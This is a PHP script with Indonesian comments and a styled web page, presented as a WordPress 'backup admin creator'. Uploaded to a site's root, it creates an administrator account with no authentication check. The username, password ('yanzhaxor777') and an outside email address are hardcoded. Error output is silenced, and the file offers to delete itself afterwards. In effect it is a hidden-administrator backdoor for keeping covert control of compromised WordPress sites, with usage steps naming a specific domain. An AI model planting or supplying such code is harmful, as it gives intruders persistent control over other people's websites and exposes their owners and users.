<?php
/**
 * WordPress One-Click Backup Admin Creator (with Self-Delete)
 * 
 * CARA PAKAI:
 * 1. Upload file ini ke folder root WordPress (sejajar wp-config.php)
 * 2. Akses via browser: http://smartte1.com/backup-admin.php
 * 3. Klik tombol "Buat Akun Backup"
 * 4. Klik tombol "Hapus File Ini" untuk menghapus otomatis
 */

// Set konstanta sebelum load WordPress (hindari warning double define)
if (!defined('WP_DEBUG'))          define('WP_DEBUG', false);
if (!defined('WP_DEBUG_LOG'))      define('WP_DEBUG_LOG', false);
if (!defined('WP_DEBUG_DISPLAY'))  define('WP_DEBUG_DISPLAY', false);

// Matikan semua error output biar bersih
error_reporting(0);
ini_set('display_errors', 0);

require_once __DIR__ . '/wp-load.php';
require_once __DIR__ . '/wp-includes/pluggable.php';

$message = '';
$message_type = '';

// Data akun backup (hardcoded)
$backup_username = 'admin_backup';
$backup_password = 'yanzhaxor777';
$backup_email    = 'roxineoid@gmail.com';

// ============ FITUR SELF-DELETE ============
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['self_delete'])) {
    $self = __FILE__;
    $deleted = false;
    
    // Coba hapus langsung
    if (@unlink($self)) {
        $deleted = true;
    } else {
        // Fallback: coba ubah permission lalu hapus
        @chmod($self, 0777);
        if (@unlink($self)) {
            $deleted = true;
        }
    }
    
    // Tampilkan halaman konfirmasi terpisah (karena file sudah tidak ada)
    ?>
    <!DOCTYPE html>
    <html lang="id">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>File Dihapus</title>
        <style>
            * { margin:0; padding:0; box-sizing:border-box; }
            body {
                font-family:'Segoe UI',Tahoma,sans-serif;
                background:linear-gradient(135deg,#1a1a2e 0%,#16213e 50%,#0f3460 100%);
                min-height:100vh; display:flex; justify-content:center; align-items:center; padding:20px;
            }
            .box {
                background:white; border-radius:16px; padding:40px; max-width:440px;
                text-align:center; box-shadow:0 25px 80px rgba(0,0,0,0.4);
            }
            .icon {
                width:70px; height:70px; border-radius:50%;
                display:inline-flex; align-items:center; justify-content:center;
                font-size:32px; color:white; margin-bottom:16px;
            }
            .ok { background:linear-gradient(135deg,#22c55e,#16a34a); }
            .fail { background:linear-gradient(135deg,#e94560,#c23152); }
            h1 { color:#1a1a2e; font-size:22px; margin-bottom:10px; }
            p { color:#555; font-size:14px; line-height:1.6; }
            code {
                background:#f1f5f9; padding:2px 6px; border-radius:4px;
                font-size:12px; color:#0f3460; word-break:break-all;
            }
            a.btn {
                display:inline-block; margin-top:20px; padding:12px 24px;
                background:linear-gradient(135deg,#0f3460,#16213e); color:white;
                text-decoration:none; border-radius:8px; font-weight:600; font-size:14px;
            }
        </style>
    </head>
    <body>
        <div class="box">
            <?php if ($deleted): ?>
                <div class="icon ok">✅</div>
                <h1>File Berhasil Dihapus</h1>
                <p>File <code>backup-admin.php</code> sudah dihapus dari server.<br>
                Tidak ada lagi akses ke halaman ini.</p>
            <?php else: ?>
                <div class="icon fail">⚠️</div>
                <h1>Gagal Menghapus Otomatis</h1>
                <p>Server menolak penghapusan file. Silakan hapus manual via
                <strong>File Manager / FTP</strong>:</p>
                <p style="margin-top:10px;"><code><?php echo htmlspecialchars(__FILE__); ?></code></p>
            <?php endif; ?>
            <a href="<?php echo esc_url(home_url('/wp-admin/')); ?>" class="btn">→ Ke WP Admin</a>
        </div>
    </body>
    </html>
    <?php
    exit;
}
// ============ END SELF-DELETE ============

// Proses jika tombol create diklik
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['create_backup'])) {
    
    if (username_exists($backup_username)) {
        $message = "Username <strong>$backup_username</strong> sudah terdaftar. Silakan gunakan akun yang sudah ada.";
        $message_type = 'error';
    } elseif (email_exists($backup_email)) {
        $message = "Email <strong>$backup_email</strong> sudah terdaftar.";
        $message_type = 'error';
    } else {
        $user_id = wp_create_user($backup_username, $backup_password, $backup_email);
        
        if (is_wp_error($user_id)) {
            $message = 'Gagal: ' . $user_id->get_error_message();
            $message_type = 'error';
        } else {
            $user = new WP_User($user_id);
            $user->set_role('administrator');
            
            $message = "✅ <strong>Akun backup berhasil dibuat!</strong><br><br>
                🔑 <strong>Username:</strong> $backup_username<br>
                🔒 <strong>Password:</strong> $backup_password<br>
                📧 <strong>Email:</strong> $backup_email<br>
                👑 <strong>Role:</strong> Administrator<br><br>
                <small>⚠️ Catat data di atas, lalu klik tombol di bawah untuk hapus file ini.</small>";
            $message_type = 'success';
        }
    }
}

$site_name = get_bloginfo('name');
?>
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Buat Akun Backup - <?php echo esc_html($site_name); ?></title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: linear-gradient(135deg, #1a1a2e 0%, #16213e 50%, #0f3460 100%);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        .container {
            background: white;
            border-radius: 16px;
            box-shadow: 0 25px 80px rgba(0, 0, 0, 0.4);
            padding: 40px;
            width: 100%;
            max-width: 440px;
            text-align: center;
        }
        .icon {
            width: 70px;
            height: 70px;
            background: linear-gradient(135deg, #e94560, #c23152);
            border-radius: 50%;
            display: inline-flex;
            align-items: center;
            justify-content: center;
            color: white;
            font-size: 32px;
            margin-bottom: 16px;
        }
        h1 {
            color: #1a1a2e;
            font-size: 22px;
            margin-bottom: 6px;
        }
        .subtitle {
            color: #666;
            font-size: 13px;
            margin-bottom: 24px;
        }
        .info-box {
            background: #f8f9fa;
            border-radius: 10px;
            padding: 16px;
            margin-bottom: 20px;
            text-align: left;
            font-size: 14px;
            line-height: 1.8;
        }
        .info-box strong { color: #0f3460; }
        .btn {
            width: 100%;
            padding: 16px;
            background: linear-gradient(135deg, #e94560, #c23152);
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: 700;
            cursor: pointer;
            transition: transform 0.15s, box-shadow 0.15s;
            letter-spacing: 0.5px;
        }
        .btn:hover {
            transform: translateY(-2px);
            box-shadow: 0 8px 25px rgba(233, 69, 96, 0.4);
        }
        .btn:active { transform: translateY(0); }
        .btn:disabled {
            background: #ccc;
            cursor: not-allowed;
            transform: none;
            box-shadow: none;
        }
        .btn-delete {
            background: linear-gradient(135deg, #111827, #374151) !important;
            margin-top: 12px;
        }
        .btn-delete:hover {
            box-shadow: 0 8px 25px rgba(17, 24, 39, 0.45) !important;
        }
        .message {
            padding: 14px 16px;
            border-radius: 8px;
            margin-bottom: 20px;
            font-size: 14px;
            line-height: 1.6;
        }
        .message.error {
            background: #fff0f0;
            border: 1px solid #ffcccc;
            color: #8b0000;
        }
        .message.success {
            background: #f0fff4;
            border: 1px solid #b7ebc5;
            color: #1a4d2e;
            word-break: break-all;
        }
        .footer {
            margin-top: 18px;
            color: #999;
            font-size: 11px;
        }
        .warn {
            color: #e94560;
            font-weight: 600;
            margin-top: 10px;
            font-size: 13px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="icon">🛡️</div>
        <h1>Buat Akun Backup Admin</h1>
        <p class="subtitle"><?php echo esc_html($site_name); ?> — Satu klik langsung jadi</p>
        
        <?php if (!empty($message)): ?>
            <div class="message <?php echo $message_type; ?>">
                <?php echo $message; ?>
            </div>
        <?php endif; ?>
        
        <?php if ($message_type !== 'success'): ?>
            <div class="info-box">
                <strong>Akun yang akan dibuat:</strong><br>
                👤 Username: <strong><?php echo $backup_username; ?></strong><br>
                📧 Email: <strong><?php echo $backup_email; ?></strong><br>
                🔒 Password: <strong>********</strong> (tersimpan)
            </div>
            
            <form method="post" action="">
                <button type="submit" name="create_backup" class="btn">
                    ⚡ Buat Akun Backup
                </button>
            </form>
        <?php else: ?>
            <p class="warn">
                ⚠️ Segera hapus file <code>backup-admin.php</code>!
            </p>

            <!-- TOMBOL SELF-DELETE -->
            <form method="post" action="" onsubmit="return confirm('Yakin hapus file backup-admin.php dari server? Tindakan ini tidak bisa dibatalkan.');">
                <button type="submit" name="self_delete" class="btn btn-delete">
                    🗑️ Hapus File Ini Sekarang
                </button>
            </form>
        <?php endif; ?>
        
        <div class="footer">
            🔒 Hapus file ini setelah selesai digunakan
        </div>
    </div>
</body>
</html>